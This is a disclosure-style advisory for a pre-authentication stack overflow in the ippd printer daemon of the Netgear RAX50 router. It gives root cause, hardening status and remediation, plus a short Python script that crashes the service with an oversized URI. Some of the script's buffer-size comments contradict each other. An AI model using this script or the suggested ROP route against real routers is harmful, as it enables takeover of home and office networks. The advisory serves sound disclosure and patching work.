# Netgear RAX50 — Pre-Authentication Stack Buffer Overflow in ippd (IPP Daemon)

## Summary

A stack-based buffer overflow exists in the `ippd` binary on the Netgear RAX50 router (firmware V1.0.18.146). The vulnerability occurs during HTTP request-line parsing, where the URI token is copied into a fixed-size stack buffer using `strcpy()` without any length validation. An unauthenticated attacker on the LAN can send a crafted HTTP request to the IPP service to overwrite the return address and achieve remote code execution.

## Affected Product

- **Model:** Netgear RAX50 (likely also RAX43, RAX48 — same firmware family)
- **Firmware:** V1.0.18.146 (latest as of December 2026)
- **Binary:** `/bin/ippd` (ARM32, ELF, stripped)
- **Service:** IPP (Internet Printing Protocol) — active when USB printer is attached (ReadySHARE)

## Severity

**High (CVSS 3.1: 8.8)**
- Attack Vector: Adjacent Network (LAN)
- Attack Complexity: Low
- Privileges Required: None
- User Interaction: None
- Impact: High (Confidentiality, Integrity, Availability)

## Vulnerability Details

### Root Cause

In function at address `0x11b64`, the HTTP request line (e.g., `GET /path HTTP/1.1`) is parsed using `strtok()` with space delimiter. The second token (the URI) is then copied into a fixed-size buffer using `strcpy()` at address `0x11c54`:

```
// Pseudocode from decompilation at 0x11c50:
uri_token = strtok(request_line, " ");   // "GET"
uri_token = strtok(NULL, " ");           // "/path..." — attacker-controlled
strcpy(context->uri_buffer + 8, uri_token);  // OVERFLOW — no length check
```

The destination buffer is at a fixed offset (`0x100c + 8`) within the connection context structure on the stack.

### Security Posture

The binary has **no stack protection mechanisms**:
- **Stack Canary:** OFF
- **PIE:** OFF (fixed addresses)
- **FORTIFY_SOURCE:** OFF
- **RELRO:** Partial
- **NX:** ON (stack not executable — requires ROP)

The absence of stack canaries means the overflow directly overwrites the saved return address with no detection.

### Authentication

**None required.** The overflow occurs during HTTP header parsing, before any authentication check is performed.

## Steps to Reproduce

### Prerequisites
- Netgear RAX50 with firmware V1.0.18.146
- USB printer attached to router (enables ReadySHARE / IPP service)
- Attacker on the same LAN segment

### Proof of Concept

```python
import socket

TARGET = "192.168.1.1"  # Router IP
PORT = 631              # IPP port (verify with nmap)

# Craft oversized URI to trigger stack overflow
# 0x40 bytes to fill buffer + 4 bytes saved FP + 4 bytes return address
payload = b"A" * 4096  # Adjust size based on buffer layout

request = b"GET /" + payload + b" HTTP/1.1\r\n"
request += b"Host: " + TARGET.encode() + b"\r\n"
request += b"\r\n"

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((TARGET, PORT))
sock.send(request)
response = sock.recv(1024)
sock.close()
```

**Note:** This PoC demonstrates the crash. A full exploit would construct a ROP chain (NX is enabled) using gadgets from the binary at fixed addresses (no PIE). The exact buffer size and return address offset should be verified on a live device.

### Expected Result
The `ippd` process crashes (segmentation fault) due to the overwritten return address. With a crafted payload, arbitrary code execution as root is achievable.

## Impact

- **Remote Code Execution** as root on the router from the LAN
- **No authentication required** — any device on the WiFi/LAN can exploit this
- **Persistence** — attacker can modify firmware, install backdoors, intercept traffic
- **Lateral movement** — compromised router enables MITM attacks on all LAN traffic

## Remediation

1. Add bounds checking before the `strcpy()` call — use `strncpy()` or `snprintf()` with the buffer size
2. Enable stack canaries (`-fstack-protector-strong`) and PIE (`-fPIE`) compiler flags for all network-facing binaries
3. Consider running `ippd` with reduced privileges (not as root)

## References

- NCC Group reported a [related stack overflow in `KC_PRINT`](https://www.nccgroup.com/research/brokenprint-a-netgear-stack-overflow/) on R6700v3 — different binary, different model, but same attack surface class (printer daemon)
- No existing CVE found for `ippd` on RAX50 as of December 2026

---

## Additional Findings from Automated Scan (fw_scan)

### Finding 5: Outdated OpenSSL 1.1.1n (HIGH)
**CWE**: CWE-1104 — OpenSSL 1.1.1 reached EOL September 2023. Known unpatched CVEs.

### Finding 6: Outdated Dropbear 2020.81 (MEDIUM)
**CWE**: CWE-1104 — dropbear <2022.83 has known auth bypass vulnerabilities.

### Finding 7: Shell Injection Patterns in wlaffinity (MEDIUM)
eval with variable expansion in `/bin/wlaffinity` lines 14, 655.
